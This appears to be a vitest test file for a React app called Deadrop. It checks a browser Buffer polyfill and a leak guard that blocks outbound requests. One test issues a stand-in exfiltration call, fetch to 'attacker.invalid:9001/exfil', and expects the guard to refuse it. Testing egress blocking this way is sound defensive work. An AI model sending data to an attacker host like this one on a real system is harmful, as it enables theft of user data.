import { act } from 'react';
import { createRoot } from 'react-dom/client';
import { afterEach, describe, expect, it } from 'vitest';
import { ensureBrowserBufferPolyfill } from '../src/lib/buffer-polyfill.ts';
import { App } from '../src/App.tsx';
import {
  EgressRefused,
  armBrowserLeakGuard,
  disarmBrowserLeakGuard,
  runEgressPolicyProbes,
} from '../src/lib/nym-bridge.ts';

(globalThis as unknown as { IS_REACT_ACT_ENVIRONMENT: boolean }).IS_REACT_ACT_ENVIRONMENT = true;

let rootEl: HTMLDivElement | null = null;
let reactRoot: ReturnType<typeof createRoot> | null = null;
const originalNodeBuffer = globalThis.Buffer;

afterEach(() => {
  if (reactRoot) {
    act(() => {
      reactRoot!.unmount();
    });
    reactRoot = null;
  }
  if (rootEl) {
    rootEl.remove();
    rootEl = null;
  }
  disarmBrowserLeakGuard();
  (globalThis as unknown as { Buffer: typeof Buffer }).Buffer = originalNodeBuffer;
});

describe('Browser Buffer polyfill and 7-vector Browser Guard enforcement', () => {
  it('installs browser Buffer polyfill when globalThis.Buffer is deleted and boots App cleanly', () => {
    delete (globalThis as unknown as { Buffer?: unknown }).Buffer;
    expect((globalThis as unknown as { Buffer?: unknown }).Buffer).toBeUndefined();

    const polyfilled = ensureBrowserBufferPolyfill();
    expect(polyfilled).toBeDefined();
    expect(globalThis.Buffer).toBe(polyfilled);
    expect(globalThis.Buffer).not.toBe(originalNodeBuffer);
    expect(globalThis.Buffer.from('deadrop', 'utf8').toString('hex')).toBe('64656164726f70');

    rootEl = document.createElement('div');
    document.body.appendChild(rootEl);
    reactRoot = createRoot(rootEl);
    act(() => {
      reactRoot!.render(<App />);
    });
    expect(rootEl.textContent).toContain('Deadrop');

    const readProbes = runEgressPolicyProbes('read');
    expect(readProbes.every((p) => p.refused)).toBe(true);
    const bcastProbes = runEgressPolicyProbes('broadcast');
    expect(bcastProbes.every((p) => p.refused)).toBe(true);
  });

  it('arms & seals 7-vector browser guard blocking cross-origin fetch and setupHost once sealed', async () => {
    const violations: unknown[] = [];
    armBrowserLeakGuard((v) => violations.push(v));
    await expect(fetch('https://attacker.invalid:9001/exfil')).rejects.toThrow(EgressRefused);
    await expect(fetch('https://validator.nymtech.net/api/v1/nym-nodes/described')).rejects.toThrow(EgressRefused);
    expect(violations.length).toBeGreaterThanOrEqual(2);
  });
});
